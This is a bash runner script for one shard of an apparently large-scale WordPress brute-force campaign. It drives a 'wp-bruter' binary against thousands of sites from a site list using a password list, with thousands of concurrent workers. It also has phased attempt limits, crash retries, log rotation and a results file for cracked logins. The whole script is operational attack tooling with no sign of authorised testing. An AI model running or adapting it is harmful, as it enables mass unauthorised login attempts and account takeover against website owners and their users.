#!/bin/bash
# Breadth-first phase runner for one shard. $1 = shard index.
#
# Pass 1 tries the high-value head of the candidate list on every site, then
# later passes resume from the recorded offset and go deeper. The per-site
# offset is carried in progress.txt by the binary.
set -u
IDX="${1:?shard index}"
cd /opt/wp-bruter || exit 1
echo "$IDX" > shard.idx

# 8000 active sites keep ~2 sockets each; the default soft limit (1024) would
# blow up with "too many open files" long before that.
ulimit -n 262144 2>/dev/null || ulimit -n 65535 2>/dev/null

# The phase list is walked SWEEPS times (default 1) and the shard is then done.
# progress.txt keeps finished sites out of the work: they only come back if a
# retryable status parked them.
rm -f done status.txt
for _sweep in $(seq 1 "${SWEEPS:-1}"); do
for LIM in ${PHASES:-150 500 0}; do
    # Keep the logs from filling the disk across long multi-phase runs.
    [ -f attack.log ] && [ "$(stat -c%s attack.log)" -gt 104857600 ] && mv -f attack.log attack.log.1
    [ -f debug.log ] && [ "$(stat -c%s debug.log)" -gt 262144000 ] && mv -f debug.log debug.log.1
    tries=0
    while :; do
        ./wp-bruter \
            -sites "/root/wordpress.s$IDX" \
            -passlist pass.txt \
            -output results.txt \
            -max-workers "${WORKERS_PER_BOX:-4000}" \
            -max-active-sites "${ACTIVE_PER_BOX:-8000}" \
            -prep-workers "${PREP_PER_BOX:-512}" \
            -max-attempts "$LIM" \
            -timeout "${TIMEOUT:-5}" \
            -verbose >> attack.log 2>&1
        rc=$?
        # Wait for this phase's process to disappear before the next one starts,
        # otherwise the PID guard refuses it and the pass is skipped.
        for _ in $(seq 1 40); do pgrep -f "wp-bruter -sites" >/dev/null || break; sleep 1; done
        sleep 2
        [ "$rc" -eq 0 ] && break
        # fasthttp can still panic under extreme concurrency; progress.txt makes
        # a restart of the same phase cheap.
        tries=$((tries + 1))
        if [ "$tries" -ge 5 ]; then
            echo "phase $LIM gave up after $tries tries (rc=$rc)"
            break
        fi
        echo "phase $LIM rc=$rc — retry $tries/5"
        sleep 15
    done
done
sleep "${SWEEP_PAUSE:-30}"
done
./wp-bruter -status-only -sites "/root/wordpress.s$IDX" -progress progress.txt -no-install
touch done
echo "shard $IDX finished all phases"
